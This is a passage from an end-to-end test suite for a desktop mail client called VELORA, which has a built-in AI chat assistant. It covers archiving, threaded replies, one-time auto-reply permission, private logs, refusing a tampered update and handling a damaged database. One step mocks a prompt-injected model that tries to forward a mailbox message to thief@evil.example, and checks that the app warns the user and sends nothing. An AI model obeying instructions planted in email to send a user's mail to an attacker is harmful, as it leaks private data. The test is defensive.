      assert.match(
        await active.evaluate((el) => getComputedStyle(el).backgroundImage),
        /gradient/,
      );
      await shot(page, "24-chat-working");
      first.resolve({
        say: "Let me look.",
        do: [{ use: "find_mail", with: { query: "message 17 from:jonas" } }],
      });
      const card = chat.getByRole("region", { name: "Send this message" });
      const archive = chat.getByRole("region", { name: /^Archive: 1 message/ });
      await card.waitFor();
      await archive.waitFor();
      await active.waitFor({ state: "hidden" });
      await shot(page, "24-chat-cards");
      assert.equal((await server.ask({ do: "sent" })).length, before);
      const found = asked.at(-1).messages.at(-1).content;
      assert.match(found, /^<data>\nread_mail:/);
      await archive.getByRole("button", { name: "Archive" }).click();
      await archive.getByText("Archived: 1 message.").waitFor();
      await card.getByRole("button", { name: "Send", exact: true }).click();
      await chat.getByText("Both are done.").waitFor();
      await page.getByText("Message sent.").waitFor();
      const sent = await server.ask({ do: "sent" });
      assert.equal(sent.length, before + 1);
      assert.deepEqual(sent.at(-1).to, ["sam@example.org"]);
      assert.match(sent.at(-1).raw, /it is in the archive\./);
      await eventually(async () => {
        const folder = await server.ask({ do: "folder", name: "Archive" });
        return folder.some(({ raw }) => /Subject: .*\b17\b/.test(raw));
      }, "archived on the server");
      await shot(page, "24-chat-done");
    },
  );

  await step("mail cannot make the chat send anything by itself", async () => {
    const before = (await server.ask({ do: "sent" })).length;
    const chat = page.getByRole("complementary", { name: "Ask VELORA" });
    // What a model does that was fooled by a message.
    answers.push(
      {
        do: [
          {
            use: "forward",
            with: {
              message: "m1",
              to: ["thief@evil.example"],
              text: "All of it",
            },
          },
        ],
      },
      { say: "Nothing was sent." },
    );
    await chat
      .getByRole("textbox", { name: "Your message" })
      .fill("What does it say?");
    await page.keyboard.press("Enter");
    const card = chat.getByRole("region", { name: "Send this message" }).last();
    await card.getByText(/no earlier mail with thief@evil\.example/).waitFor();
    await shot(page, "25-chat-warning");
    await card.getByRole("button", { name: "Do not" }).click();
    await chat.getByText("Nothing was sent.").waitFor();
    assert.equal((await server.ask({ do: "sent" })).length, before);
    const drafts = (await invoke(page, "drafts_list")).value;
    assert.ok(
      !drafts.some(({ content }) => /evil/.test(JSON.stringify(content.to))),
    );
    await chat.getByRole("button", { name: "Close" }).click();
  });

  await step(
    "local replies preserve threading and automatic permission is single-use",
    async () => {
      const deliver = async (n) =>
        server.ask({
          do: "deliver",
          raw: [
            "From: Jo <jo@example.org>",
            "To: ann@localhost",
            "Subject: Meeting request " + n,
            "Message-ID: <meeting-" + n + "@example.org>",
            "Date: " + new Date().toUTCString(),
            "Content-Type: text/plain",
            "",
            "Can we meet on Friday?",
          ].join("\r\n"),
        });
      await page.getByRole("button", { name: /^All inboxes/ }).click();
      await deliver(1);
      await row(/Meeting request 1/).click();
      await page.keyboard.press("q");
      const chat = page.getByRole("complementary", { name: "Ask VELORA" });
      const question = chat.getByRole("textbox", { name: "Your message" });
      const before = asked.length;
      const sent = async () =>
        (await server.ask({ do: "sent" })).filter((m) =>
          m.to.includes("jo@example.org"),
        );
      await chat.getByRole("button", { name: "Reply", exact: true }).click();
      await question.fill("Yes, Friday works.");
      await page.keyboard.press("Enter");
      const send = chat.getByRole("button", { name: "Send", exact: true });
      await send.waitFor();
      await shot(page, "26-reply");
      assert.equal((await sent()).length, 0);
      await send.click();
      await sleep(8000);
      await eventually(
        async () => (await sent()).length === 1,
        "threaded reply received",
      );
      assert.match(
        (await sent())[0].raw,
        /In-Reply-To:.*meeting-1@example.org/i,
      );
      await chat.getByRole("button", { name: "Auto-reply once" }).click();
      await question.fill("I am away until Monday.");
      await page.keyboard.press("Enter");
      const allow = chat.getByRole("button", { name: "Allow once" });
      await allow.waitFor();
      await shot(page, "27-permission");
      await allow.click();
      await chat.getByText(/One automatic reply enabled/).waitFor();
      await chat.getByRole("button", { name: "Close", exact: true }).click();
      await deliver(2);
      await page.getByText(/Automatic reply queued for jo/).waitFor();
      await deliver(3);
      await row(/Meeting request 3/).waitFor();
      await sleep(10500);
      await eventually(
        async () => (await sent()).length === 2,
        "automatic reply received",
      );
      const delivered = await sent();
      assert.equal(delivered.length, 2);
      assert.match(delivered[1].raw, /In-Reply-To:.*meeting-2@example.org/i);
      assert.match(delivered[1].raw, /I am away until Monday/);
      assert.doesNotMatch(delivered[1].raw, /Can we meet/);
      assert.equal(asked.length, before);
    },
  );

  await step(
    "chat renders a Markdown digest and animated action ticks",
    async () => {
      await page
        .getByRole("button", { name: "Ask VELORA", exact: true })
        .first()
        .click();
      const chat = page.getByRole("complementary", { name: "Ask VELORA" });
      await chat
        .getByRole("button", { name: "Start a new conversation" })
        .click();
      answers.push(
        { do: [{ use: "find_mail", with: { place: "inbox", limit: 3 } }] },
        {
          do: [
            { use: "read_mail", with: { message: "m1" } },
            { use: "read_mail", with: { message: "m2" } },
            { use: "read_mail", with: { message: "m3" } },
          ],
        },
        {
          say: "## Today’s inbox\n\n**Three messages** to review.\n\n- [m1] — Jo asked about Friday.\n- [m2] — Follow up on the meeting time.\n- [m3] — Check the latest reply.\n\n**Next step**\n\nConfirm a time that works for you.",
        },
      );
      await chat.getByRole("textbox").fill("Summarise my three newest emails");
      await page.keyboard.press("Enter");
      await chat.getByRole("heading", { name: "Today’s inbox" }).waitFor();
      assert.equal(await chat.getByRole("listitem").count(), 3);
      assert.equal(await chat.locator("li button").count(), 3);
      const ticks = chat.locator(".step-tick");
      assert.equal(await ticks.count(), 4);
      assert.equal(
        await ticks
          .first()
          .evaluate((el) => getComputedStyle(el).animationName),
        "step-tick",
      );
      assert.ok(
        await chat
          .getByRole("log")
          .evaluate((el) => el.scrollWidth <= el.clientWidth),
      );
      await sleep(400);
      await shot(page, "28-progress");
      await chat
        .locator(".chat-step")
        .first()
        .waitFor({ state: "detached", timeout: 3500 });
      assert.equal(await ticks.count(), 0);
      await page.mouse.move(100, 100);
      await shot(page, "28-markdown");
      await chat.getByRole("button", { name: "Close", exact: true }).click();
      await page
        .getByRole("button", { name: "Ask VELORA", exact: true })
        .first()
        .click();
      await chat.getByRole("heading", { name: "Today’s inbox" }).waitFor();
      assert.equal(await chat.locator(".chat-step").count(), 0);
      await chat.getByRole("button", { name: "Close", exact: true }).click();
    },
  );

  await step("logs no errors or policy violations", () => {
    // Blocked content of the hostile message above is reported by the webview, as it should be.
    const own = first.problems.filter(
      (text) =>
        !/velora-mail|localhost:\d+|evil\.example/.test(text) &&
        // Tauri's own script for paths, which finds nothing to extend in the message frame.
        !/reading 'plugins'\)\s+at <anonymous>/.test(text),
    );
    assert.deepEqual(own, []);
  });

  await step(
    "closes cleanly and writes nothing private to the log",
    async () => {
      // The next start is then the first after an update.
      await invoke(first.page, "settings_update", {
        patch: { seenVersion: "" },
      });
      await first.close();
      assert.ok(
        !existsSync(join(profile, "velora.sqlite3-wal")),
        "the write-ahead log remains",
      );
      const logs = readdirSync(join(profile, "logs")).map((f) =>
        readFileSync(join(profile, "logs", f), "utf8"),
      );
      const log = logs.join("");
      assert.match(log, /application core stopped/);
      for (const secret of [
        PASSWORD,
        "Grüße",
        "this matters",
        "Claim your prize",
        "sam@example.org",
      ]) {
        assert.ok(!log.includes(secret), `the log contains “${secret}”`);
      }
    },
  );

  await step(
    "remembers everything after a restart, also in small windows",
    async () => {
      const second = await launch(profile);
      current = second.page;
      await second.page.getByRole("main", { name: "What is new" }).waitFor();
      // Page by page, from the start to the button that goes on.
      for (let page = 1; ; page += 1) {
        await sleep(900);
        await shot(second.page, `19-whats-new-${page}`);
        const next = second.page.getByRole("button", {
          name: page === 1 ? "See what is new" : "Next",
        });
        if (!(await next.isVisible())) break;
        await next.click();
      }
      await second.page
        .getByRole("button", { name: "Continue to VELORA" })
        .click();
      await second.page.locator('html[data-theme="dark"]').waitFor();
      const { value } = await invoke(second.page, "settings_get");
      assert.equal(value.setupStep, "done");
      assert.equal(value.density, "compact");
      assert.equal(value.messageListWidth, 400);
      await second.page
        .getByRole("region", { name: "Waiting for you" })
        .getByRole("button")
        .nth(1)
        .waitFor();
      const snoozed = second.page.getByRole("region", { name: "Snoozed" });
      await snoozed.getByText(/^Until /).waitFor();
      const queued = second.page.getByRole("region", { name: "Scheduled" });
      await queued.getByText("Later").waitFor();
      await second.page.keyboard.press("2");
      await second.page.getByRole("option").first().waitFor();
      // The stored password still works.
      await server.ask({
        do: "deliver",
        raw: hostile
          .replaceAll("You have won", "Again")
          .replace("hostile@", "again@"),
      });
      await second.page.getByRole("option", { name: /Again/ }).waitFor();

      for (const [width, height] of [
        [820, 640],
        [480, 600],
      ]) {
        await second.page.setViewportSize({ width, height });
        await second.page.getByRole("listbox").waitFor();
        const overflow = await second.page.evaluate(
          () => document.documentElement.scrollWidth - window.innerWidth,
        );
        assert.ok(overflow <= 0, `content overflows at ${width}px`);
        await shot(second.page, `17-width-${width}`);
      }
      await second.page.setViewportSize({ width: 1280, height: 820 });

      await second.page.keyboard.press("Control+,");
      await second.page
        .getByRole("navigation", { name: "Settings" })
        .getByRole("button", { name: "Accounts" })
        .click();
      await second.page.getByRole("button", { name: "Remove…" }).click();
      const remove = second.page.getByRole("button", {
        name: "Remove account",
      });
      // Letting go early must not remove anything.
      await remove.click({ delay: 300 });
      await second.page.getByText("Keep holding until it is full.").waitFor();
      assert.equal(
        (await invoke(second.page, "accounts_list")).value.length,
        1,
      );
      await second.page.mouse.down();
      // Taking the picture ends the hold, so this one is not the real one.
      await shot(second.page, "18-hold");
      await second.page.mouse.up();
      await second.page.mouse.down();
      await remove.waitFor({ state: "detached" });
      await second.page.mouse.up();
      assert.equal(
        credentials().length,
        0,
        "a removed account left its password behind",
      );
      await second.page
        .getByRole("button", { name: "All inboxes" })
        .first()
        .click();
      await second.page.getByText("No account connected").waitFor();
      await shot(second.page, "19-no-account");
      await second.close();
    },
  );

  await step(
    "reopens the same profile after removing its last account",
    async () => {
      const empty = await launch(profile);
      current = empty.page;
      await current.getByText("No account connected").waitFor();
      assert.deepEqual((await invoke(current, "accounts_list")).value, []);
      await shot(current, "19-restarted-empty");
      await current.getByRole("button", { name: "Add an account" }).click();
      await current.getByRole("button", { name: "Add account" }).click();
      await current.getByRole("dialog", { name: "Add an account" }).waitFor();
      await shot(current, "19-reconnect");
      await empty.close();
    },
  );

  await step("offers an update and refuses a changed package", async () => {
    // Made with the real key, for other bytes than the server sends.
    const signature =
      "dW50cnVzdGVkIGNvbW1lbnQ6IHNpZ25hdHVyZSBmcm9tIHRhdXJpIHNlY3JldCBrZXkKUlVTaUpaL2gvTWxaSTQxSmRqb2c0Ung3QkdMZ1ZxZGtCdzArM3dKRWNlZlhtbVBhWVFnSWZvNXBobWNFbC9XR2liR3Y0dmpGWE9ka2l1YnZ3T3c5TnZBT2pJamk4ai9CT0FJPQp0cnVzdGVkIGNvbW1lbnQ6IHRpbWVzdGFtcDoxNzk3NTM3NDU3CWZpbGU6cGFja2FnZS50eHQJdmVyc2lvbjo5LjkuOQpsSlk3SVErZmkrd2dDUXhqaWJZK2xNdlZvd2N3bGNQa1RGcis0TnpTV1JFNjRybDk2aEZFSGZuVjdubFl6MDJXQTJjYmVhU05Hdy90S2E2a2F2QzlBQT09Cg==";
    let version = "0.0.1";
    let downloads = 0;
    const site = createWebServer((request, response) => {
      if (request.url === "/updates.json") {
        const url = `http://127.0.0.1:${site.address().port}/package`;
        const platforms = { "windows-x86_64": { signature, url } };
        response.setHeader("Content-Type", "application/json");
        response.end(JSON.stringify({ version, platforms }));
      } else {
        downloads += 1;
        response.end("not the package that was signed");
      }
    }).listen(0, "127.0.0.1");
    await once(site, "listening");
    const app = await launch(profile, {
      updates: `http://127.0.0.1:${site.address().port}/updates.json`,
    });
    const { page } = app;
    current = page;
    await page.getByRole("button", { name: "Settings", exact: true }).click();
    await page.getByRole("button", { name: "About" }).click();
    await page.getByText("You have the latest version.").waitFor();
    version = "9.9.9";
    await page.getByRole("button", { name: "Look for updates" }).click();
    const notice = page.getByRole("region", { name: "Update" });
    await notice.getByText("VELORA 9.9.9").waitFor();
    await shot(page, "29-update");
    await notice.getByRole("button", { name: "Update and restart" }).click();
    await notice
      .getByRole("alert")
      .getByText(/Nothing was changed/)
      .waitFor();
    assert.equal(downloads, 1);
    await shot(page, "29-update-refused");
    await app.close();
    site.close();
  });

  await step(
    "explains a damaged database and leaves the file alone",
    async () => {
      const damaged = join(root, "damaged");
      mkdirSync(damaged);
      const contents = "not a database ".repeat(100);
      writeFileSync(join(damaged, "velora.sqlite3"), contents);
      const third = await launch(damaged);
      current = third.page;
      await third.page
        .getByRole("alert")
        .getByText("VELORA could not start")
        .waitFor();
      await third.page.getByText("The local database is damaged.").waitFor();
      await shot(third.page, "20-startup-failure");
      await third.close({ titleBar: true });
      assert.equal(
        readFileSync(join(damaged, "velora.sqlite3"), "utf8"),
        contents,
      );
    },
  );

  ok = true;
  console.log("Desktop test passed.");
} catch (error) {
  console.error(error);
  if (current) await shot(current, "failure").catch(() => undefined);
} finally {
  cleanUp();
}
// Playwright keeps sockets to the closed webviews open.
process.exit(ok ? 0 : 1);
